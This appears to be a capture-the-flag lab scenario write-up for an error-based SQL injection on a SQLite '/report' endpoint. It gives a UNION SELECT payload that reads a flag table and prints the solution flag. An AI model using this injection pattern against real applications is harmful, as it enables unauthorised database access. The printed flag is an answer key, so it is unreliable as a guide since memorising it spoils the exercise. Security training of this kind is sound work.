# Scenario 003 — Error-based SQL injection leaking schema

**Port:** 8003 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SQLI-ERR

Errors are reflected, but SQLite is permissive — UNION is the most reliable:
```
/report?id=0 UNION SELECT 0, value FROM flag-- -
```
The response embeds the flag in the rows array.

## Flag
`FLAG{a4d02a55b5fdd6cb1d4c9755b027e487}`
